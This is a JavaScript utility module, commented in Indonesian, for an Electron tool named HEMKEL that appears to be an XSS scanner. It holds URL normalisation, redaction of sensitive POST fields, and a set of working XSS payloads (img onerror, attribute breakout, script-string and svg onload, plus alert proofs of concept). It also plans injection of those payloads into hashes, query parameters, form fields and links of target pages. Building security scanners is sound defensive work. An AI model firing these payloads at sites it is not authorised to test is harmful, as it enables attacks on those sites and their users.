// Util murni GUI Electron HEMKEL — dipakai renderer + dites via node.
(function (root, factory) {
  const api = factory();
  if (typeof module === "object" && module.exports) module.exports = api;
  root.HemkelUtils = api;
})(typeof self !== "undefined" ? self : this, function () {
  "use strict";

  const SEARCH_ENGINES = {
    duckduckgo: "https://duckduckgo.com/?q=",
    google: "https://www.google.com/search?q=",
    bing: "https://www.bing.com/search?q=",
  };

  function isLocalHost(host) {
    return ["localhost", "127.0.0.1", "[::1]", "::1"].includes(
      String(host || "").toLowerCase());
  }

  // Input omnibox -> URL. "example.com/x" -> https, "localhost:8765" -> http,
  // teks bebas -> pencarian. Skema berbahaya (javascript:, data:, file:)
  // tidak pernah diteruskan sebagai navigasi dari omnibox.
  function normalizeOmnibox(input, engine) {
    const s = String(input || "").trim();
    if (!s) return "";
    if (/^(javascript|data|vbscript|file|about|chrome|devtools):/i.test(s)) {
      return "";
    }
    if (/^https?:\/\//i.test(s)) return s;
    const looksLikeHost =
      /^[^\s]+\.[a-z]{2,}(:\d+)?([/?#].*)?$/i.test(s) ||
      /^(localhost|127\.0\.0\.1|\[::1\])(:\d+)?([/?#].*)?$/i.test(s) ||
      /^\d{1,3}(\.\d{1,3}){3}(:\d+)?([/?#].*)?$/.test(s);
    if (looksLikeHost && !s.includes(" ")) {
      const host = s.split("/")[0].split(":")[0];
      return (isLocalHost(host) ? "http://" : "https://") + s;
    }
    const base = SEARCH_ENGINES[engine] || SEARCH_ENGINES.duckduckgo;
    return base + encodeURIComponent(s);
  }

  function isScannableUrl(url) {
    try {
      const u = new URL(url);
      return u.protocol === "http:" || u.protocol === "https:";
    } catch (e) {
      return false;
    }
  }

  // Body POST urlencoded hasil tangkapan browser: kembalikan string aman
  // untuk di-scan ulang, atau null bila mengandung field sensitif.
  const SENSITIVE_FIELD =
    /(password|passwd|pwd|otp|mfa|2fa|csrf|xsrf|authenticity|api[_-]?key|secret|(^|[_-])token([_-]|$)|(^|[_-])pass([_-]|$))/i;
  function sanitizePostBody(body) {
    if (!body || typeof body !== "string" || body.length > 8192) return null;
    if (/[\r\n]/.test(body)) return null;
    let params;
    try {
      params = new URLSearchParams(body);
    } catch (e) {
      return null;
    }
    const kept = [];
    for (const [name, value] of params.entries()) {
      if (SENSITIVE_FIELD.test(name)) return null; // ada password/token: skip total
      kept.push([name, value]);
    }
    if (!kept.length) return null;
    return new URLSearchParams(kept).toString();
  }

  function hostOf(url) {
    try {
      return new URL(url).host;
    } catch (e) {
      return "";
    }
  }

  // Payload auto-inject: bukan alert (memblokir), tapi set document.title
  // ke token unik — title berubah = JS benar-benar eksekusi di Chromium.
  function markerPayloads(token) {
    // Token DIPECAH via concatenation: payload tidak pernah mengandung
    // token utuh. Ini kritis — halaman yang memantulkan input ke <title>
    // sebagai teks (mis. search engine: title = query) akan memuat teks
    // payload, dan token utuh di dalamnya terbaca seolah eksekusi JS.
    // Dengan pecahan, title hanya menjadi token utuh bila JS benar-benar
    // menjalankan concatenation-nya.
    const half = Math.ceil(token.length / 2);
    const set = "document.title='" + token.slice(0, half) + "'+'" +
      token.slice(half) + "'";
    // img onerror sebagai payload utama: terbukti terpicu juga saat
    // disisipkan via innerHTML setelah load (input handler SPA), di mana
    // svg onload hasil innerHTML pasca-load tidak selalu fire di Chromium.
    return [
      { name: "html", payload: "<img src=x onerror=\"" + set + "\">",
        alertPayload: "<img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "attr-breakout",
        payload: "\"><img src=x onerror=\"" + set + "\">",
        alertPayload: "\"><img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "attr-single",
        payload: "'><img src=x onerror=\"" + set + "\">",
        alertPayload: "'><img src=x onerror=alert('HEMKEL-XSS')>" },
      { name: "js-string", payload: "';" + set + ";//",
        alertPayload: "';alert('HEMKEL-XSS');//" },
      { name: "js-template", payload: "${" + set + "}",
        alertPayload: "${alert('HEMKEL-XSS')}" },
      { name: "svg-onload", payload: "<svg onload=\"" + set + "\">",
        alertPayload: "<svg onload=alert('HEMKEL-XSS')>" },
    ];
  }

  // URL injeksi untuk sumber hash / parameter query.
  function buildInjectUrl(url, source, payload) {
    const u = new URL(url);
    if (source.kind === "hash") {
      u.hash = payload;
    } else if (source.kind === "query") {
      u.searchParams.set(source.param, payload);
    } else {
      return "";
    }
    return u.toString();
  }

  const DANGEROUS_ACTION =
    /\/(logout|signout|delete|remove|destroy|drop|unsubscribe)(\/|$|\?)/i;
  const SKIP_INPUT_TYPES = new Set(["password", "file", "submit", "button",
    "checkbox", "radio", "image", "reset", "hidden"]);
  const SENSITIVE_NAME =
    /(password|passwd|pwd|otp|mfa|2fa|csrf|xsrf|authenticity|api[_-]?key|secret|(^|[_-])token([_-]|$))/i;

  // Dari inventory DOM halaman -> daftar job auto-inject yang aman diuji:
  // hash, parameter query, field form (tanpa password), input yatim.
  // Maksimal dibatasi agar satu halaman tidak membanjiri target.
  function planInjectJobs(inventory, token) {
    const jobs = [];
    const url = inventory.url;
    if (!isScannableUrl(url)) return jobs;
    const payloads = markerPayloads(token);
    const pick = (...names) =>
      payloads.filter((p) => names.includes(p.name));

    for (const p of pick("html", "attr-breakout", "js-string")) {
      jobs.push({ kind: "hash", type: "dom", method: "GET", param: "#hash",
        label: "DOM location.hash", payloadName: p.name,
        payload: p.payload, alertPayload: p.alertPayload,
        url: buildInjectUrl(url, { kind: "hash" }, p.payload),
        pocUrl: buildInjectUrl(url, { kind: "hash" }, p.alertPayload) });
    }
    for (const param of (inventory.queryParams || []).slice(0, 5)) {
      for (const p of pick("html", "attr-breakout", "js-string")) {
        jobs.push({ kind: "query", type: "reflected", method: "GET",
          param, label: "parameter query ?" + param,
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload,
          url: buildInjectUrl(url, { kind: "query", param }, p.payload),
          pocUrl: buildInjectUrl(url, { kind: "query", param },
            p.alertPayload) });
      }
    }
    let fieldJobs = 0;
    for (const form of inventory.forms || []) {
      if (form.hasPassword) continue;
      if (DANGEROUS_ACTION.test(form.action || "")) continue;
      for (const field of form.fields || []) {
        if (fieldJobs >= 8) break;
        if (!field.name || SKIP_INPUT_TYPES.has(field.type) ||
            SENSITIVE_NAME.test(field.name)) continue;
        fieldJobs++;
        for (const p of pick("html", "attr-breakout")) {
          jobs.push({ kind: "form", type: "reflected",
            method: (form.method || "GET").toUpperCase(),
            param: field.name,
            label: "input form " + form.method + " " +
              (form.action || url) + " field=" + field.name,
            payloadName: p.name, payload: p.payload,
            alertPayload: p.alertPayload, url, pocUrl: "",
            formIndex: form.index, fieldName: field.name });
        }
      }
    }
    let orphanJobs = 0;
    for (const input of inventory.orphanInputs || []) {
      if (orphanJobs >= 5) break;
      const name = input.name || input.id;
      if (!name || SKIP_INPUT_TYPES.has(input.type) ||
          SENSITIVE_NAME.test(name)) continue;
      orphanJobs++;
      const p = payloads[0];
      jobs.push({ kind: "orphan", type: "dom", method: "DOM",
        param: name, label: "input tanpa form #" + name +
          " (event input/change/Enter)",
        payloadName: p.name, payload: p.payload,
        alertPayload: p.alertPayload, url, pocUrl: "",
        inputId: input.id || "", inputName: input.name || "" });
    }
    // link berparameter di halaman: inject parameternya juga (maks 5 link,
    // 1 payload html per parameter) — permukaan yang sering luput
    let linkJobs = 0;
    const seenLink = new Set();
    for (const link of inventory.linksWithParams || []) {
      if (linkJobs >= 5) break;
      if (!isScannableUrl(link.href)) continue;
      for (const param of link.params || []) {
        if (linkJobs >= 5) break;
        const key = link.href.split("?")[0] + "?" + param;
        if (seenLink.has(key)) continue;
        seenLink.add(key);
        linkJobs++;
        const p = payloads[0];
        jobs.push({ kind: "link", type: "reflected", method: "GET",
          param, label: "parameter link " + link.href,
          payloadName: p.name, payload: p.payload,
          alertPayload: p.alertPayload,
          url: buildInjectUrl(link.href, { kind: "query", param },
            p.payload),
          pocUrl: buildInjectUrl(link.href, { kind: "query", param },
            p.alertPayload) });
      }
    }
    return jobs.slice(0, 56);
  }

  // Ganti token job dengan token unik per job. Payload harus dibangun
  // ulang dari markerPayloads (token di dalamnya terpecah, jadi replace
  // string token utuh tidak akan pernah kena), URL injeksi dibangun ulang
  // untuk kind hash/query/link; form/orphan URL-nya halaman itu sendiri.
  function retokenizeJob(job, newToken) {
    const fresh = markerPayloads(newToken)
      .find((p) => p.name === job.payloadName);
    if (!fresh) return { ...job };
    const out = { ...job, payload: fresh.payload };
    if (job.kind === "hash") {
      out.url = buildInjectUrl(job.url, { kind: "hash" }, fresh.payload);
    } else if (job.kind === "query" || job.kind === "link") {
      out.url = buildInjectUrl(job.url,
        { kind: "query", param: job.param }, fresh.payload);
    }
    return out;
  }

  function verdictKind(verdict) {
    if (["EXECUTION-CONFIRMED", "BLIND-CONFIRMED"].includes(verdict)) return "exec";
    if (["DOM-INDICATION", "BLIND-SENT"].includes(verdict)) return "dom";
    return "refl";
  }

  return { normalizeOmnibox, isScannableUrl, sanitizePostBody, hostOf,
           verdictKind, markerPayloads, buildInjectUrl, planInjectJobs,
           retokenizeJob,
           SEARCH_ENGINES };
});
